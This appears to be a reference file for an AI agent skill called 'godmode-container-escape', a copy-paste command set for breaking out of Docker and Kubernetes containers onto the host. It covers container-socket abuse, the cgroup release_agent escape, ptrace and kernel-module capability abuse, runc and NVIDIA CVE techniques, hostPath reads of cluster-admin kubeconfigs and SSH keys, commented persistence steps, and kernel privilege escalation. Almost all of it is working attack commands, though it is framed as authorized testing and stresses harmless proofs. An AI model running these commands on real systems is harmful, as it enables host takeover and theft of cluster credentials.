# Container Escape Arsenal — `godmode-container-escape`

Exhaustive, copy-paste command set for authorized container-to-host breakout. `SKILL.md` carries the methodology and the curated subset; this file is the long tail. Pick by the primitive your enumeration found. Nothing here is destructive by default — every "proof" reads a host-only file; gate writes/persistence.

Legend: `<node>`, `<pod>`, `<role>` = fill in; prefer reading `/etc/hostname`, `/etc/kubernetes/admin.conf`, or a client-planted canary over any write.

---

## 1. Enumeration — "am I contained, and how do I get out?"

```bash
# Containerized? under what runtime?
cat /proc/1/cgroup                      # docker/ kubepods/ containerd paths; empty-ish on cgroup v2
ls -la /.dockerenv /run/.containerenv 2>/dev/null   # Docker / Podman markers
cat /proc/self/mountinfo | grep -i overlay          # overlay upperdir = host path (release_agent needs it)
systemd-detect-virt -c 2>/dev/null                  # 'docker'/'podman'/'lxc' or 'none'

# Capabilities (the escape selector)
grep -E 'Cap(Inh|Prm|Eff|Bnd|Amb)' /proc/self/status
capsh --decode=$(grep CapEff /proc/self/status|awk '{print $2}')
getpcaps $$ 2>/dev/null
# Escape-grade: CAP_SYS_ADMIN, CAP_SYS_PTRACE, CAP_SYS_MODULE, CAP_DAC_READ_SEARCH, CAP_DAC_OVERRIDE

# Seccomp / LSM posture
grep Seccomp /proc/self/status          # 0 = none (great), 2 = filtered
cat /proc/self/attr/current 2>/dev/null # AppArmor profile ('unconfined' = no AppArmor)
cat /sys/kernel/security/apparmor/profiles 2>/dev/null | head
id; cat /proc/self/uid_map             # userns? 0 0 4294967295 = NOT namespaced (host root == container root)

# cgroup version (decides release_agent viability)
stat -fc %T /sys/fs/cgroup             # 'cgroup2fs' = v2 (no release_agent); 'tmpfs' = v1 present
cat /sys/fs/cgroup/cgroup.controllers 2>/dev/null   # exists => v2

# What is mounted in from the host?
mount | grep -Ei 'docker.sock|containerd.sock|crio.sock|hostpath|/host|/proc|/var/run'
findmnt -o TARGET,SOURCE,FSTYPE,OPTIONS
cat /proc/mounts | grep -vE 'proc|sysfs|cgroup|tmpfs|overlay|mqueue|shm|devpts'
ls -la /dev/                            # host devices? /dev/sda, /dev/kmsg, /dev/mem = privileged

# Shared host namespaces?
ls -la /proc/1/ns/                      # compare inode #s to host if observable
ip addr; ip route                       # hostNetwork: true?
ps aux | head                           # hostPID: true exposes host processes

# Automated
amicontained                            # runtime, caps, seccomp, namespaces in one shot
./deepce.sh -e                          # sockets, mounts, caps, known escapes, auto-exploit
kdigger dig all                         # k8s-aware container context
```

---

## 2. Mounted container socket (highest reliability)

```bash
# Docker socket — REST API (no docker CLI needed)
curl -s --unix-socket /var/run/docker.sock http://localhost/version
# create+start a container that bind-mounts host / and reads a host-only file (reversible proof)
curl -s -XPOST --unix-socket /var/run/docker.sock -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["cat","/host/etc/hostname"],"HostConfig":{"Binds":["/:/host"]}}' \
  http://localhost/containers/create                 # -> {"Id":"..."}
curl -s -XPOST --unix-socket /var/run/docker.sock http://localhost/containers/<Id>/start
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/<Id>/logs?stdout=1
# docker CLI if present:
docker -H unix:///var/run/docker.sock run -v /:/host --rm -it alpine chroot /host sh

# containerd socket
ctr --address /run/containerd/containerd.sock images ls
ctr --address /run/containerd/containerd.sock run --rm --mount type=bind,src=/,dst=/host,options=rbind \
  docker.io/library/alpine:latest poc cat /host/etc/hostname

# CRI-O / generic CRI
crictl --runtime-endpoint unix:///run/crio/crio.sock ps
crictl --runtime-endpoint unix:///var/run/dockershim.sock pods

# Podman socket
curl -s --unix-socket /run/podman/podman.sock http://d/v4.0.0/libpod/info
```

---

## 3. Privileged / CAP_SYS_ADMIN — cgroup v1 `release_agent`

```bash
# cgroup v1 (stat -fc %T /sys/fs/cgroup == tmpfs). Host runs release_agent as root on cgroup-empty.
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /etc/mtab | head -1)   # container root as seen from the host
orig_agent=$(cat /tmp/cgrp/release_agent)                                # restore later (hierarchy-wide setting)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
# harmless marker; $host_path expands now, so the host writes into our upperdir (= /output here)
printf '#!/bin/sh\nid > %s/output\nhostname >> %s/output\n' "$host_path" "$host_path" > /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"      # enter+exit empties the cgroup -> fires release_agent
sleep 1; cat /output                               # uid=0(root) + the HOST hostname
# teardown: restore release_agent, delete /cmd and /output, rmdir x, umount and rmdir /tmp/cgrp
echo "$orig_agent" > /tmp/cgrp/release_agent
# Felix Wilhelm (2019-07-17); walkthrough: Trail of Bits, 2019-07-19. Never read /etc/shadow as "proof".
```

CVE-2022-0492 variant (unprivileged container, missing cap check): `unshare -UrmC` a new user+mount ns first, then run the same `release_agent` sequence. Only works on kernels before the fix.

```bash
# cgroup v2 host (no release_agent): use delegated controllers / device access, or a different primitive.
# If /dev/sda etc. are present (privileged), mount the host disk directly:
fdisk -l 2>/dev/null; mkdir /mnt/host && mount /dev/sda1 /mnt/host && ls /mnt/host
```

---

## 4. Capability-specific primitives

```bash
# CAP_SYS_MODULE — load a kernel module = instant ring-0 on host
cat > reverse.c <<'EOF'  /* module init runs a host usermode-helper (authorized lab only) */
EOF
# build against host headers if present; insmod evil.ko  -> code runs in kernel context

# CAP_SYS_PTRACE + hostPID:true — inject into a host root process
ps -ef                                   # host processes visible
gdb -p <host_root_pid> -batch -ex 'call (int)system("id > /tmp/proof")'
# or shellcode injection via /proc/<pid>/mem

# CAP_DAC_READ_SEARCH — "Shocker": open_by_handle_at brute-forces host inodes
# public PoC (shocker.c) reads a host file by brute-forcing its inode file handle (needs the cap, no mount);
#   point it at a harmless marker such as /etc/hostname, never at credential files

# CAP_DAC_OVERRIDE + a writable host-backed file -> edit it regardless of perms
```

---

## 5. runc / BuildKit / NVIDIA CVEs

```bash
# Version check first (on the node or infer from package):
runc --version; buildkitd --version 2>/dev/null; nvidia-ctk --version 2>/dev/null

# CVE-2019-5736 (/proc/self/exe) — needs root-in-container + an admin `docker exec` afterward.
#   Overwrites the HOST runc binary (DESTRUCTIVE, loud). Public PoC: Frichetten/CVE-2019-5736-PoC.
printf '#!/proc/self/exe\n' > /bin/sh   # lab marker only; real PoC races the fd open-for-write

# CVE-2024-21626 (Leaky Vessels, runc <=1.1.11) — leaked fd resolves into host fs
ls -la /proc/self/fd/                    # find an fd pointing outside the rootfs
cat /proc/self/fd/<n>/../../../../etc/hostname
# via image: WORKDIR /proc/self/fd/8  then a run step reads the host root

# CVE-2025-31133/52565/52881 (runc <1.2.8/1.3.3) — symlink race at container CREATION.
#   Pre-stage a symlink so runc's bind-mount of /dev/null, /dev/pts/N, or a procfs write
#   resolves to /proc/sys/kernel/core_pattern, then force a crash to run a host handler:
echo '|/proc/%P/root/payload' > <mapped>/sys/kernel/core_pattern   # host runs payload on next crash
#   Delivered via a crafted image / `RUN --mount=...` / custom OCI mounts. Study CNCF/Sysdig PoC.

# CVE-2025-23266 (NVIDIAScape, NCT <=1.17.7) — image LD_PRELOAD honoured by createContainer hook
#   FROM busybox / ENV LD_PRELOAD=/proc/self/cwd/poc.so  -> poc.so ctor runs as root on GPU node
```

---

## 6. Host mounts (hostPath) — no exploit needed

```bash
# /host or similar = node root mounted in. Read node-only evidence first.
cat /host/etc/hostname
cat /host/etc/kubernetes/admin.conf 2>/dev/null     # control-plane cluster-admin kubeconfig
ls -la /host/root/.ssh/ /host/var/lib/kubelet/ 2>/dev/null
# GATED persistence proofs (authorized + reversible only):
# echo 'ssh-ed25519 AAAA...authorized-test-key' >> /host/root/.ssh/authorized_keys
# reversible cron marker in /host/etc/cron.d/ ; remove at teardown
```

## 7. nsenter into host PID 1 (shared namespaces / privileged)

```bash
nsenter -t 1 -m -u -i -n -p -- id            # enter host mount/uts/ipc/net/pid ns of PID 1
nsenter -t 1 -m -- cat /etc/hostname         # just the mount ns is enough to read host fs
```

## 8. Host kernel LPE (last resort)

```bash
uname -a                                     # match to a kernel LPE
# Dirty Pipe CVE-2022-0847 (5.8–5.16.11): overwrite read-only host files via pipe splice
# nf_tables CVE-2024-1086: UAF -> root (needs user namespaces / unprivileged netfilter)
# Dirty COW CVE-2016-5195 (older); PwnKit CVE-2021-4034 (if pkexec present on host-shared fs)
# Confirm seccomp allows the needed syscalls (grep Seccomp /proc/self/status) before relying on one.
# Kernel exploits can PANIC the node -> every pod dies. Schedule + authorize explicitly.
```

## 9. Evidence checklist

Record, per escape: the exact capability/mount/socket/CVE that enabled it; the single host-only file you read; `nsenter`/`chroot` proof with `hostname`; and the one-line remediation (drop the cap, unmount the socket, patch runc/NCT, enforce PSA `restricted`).
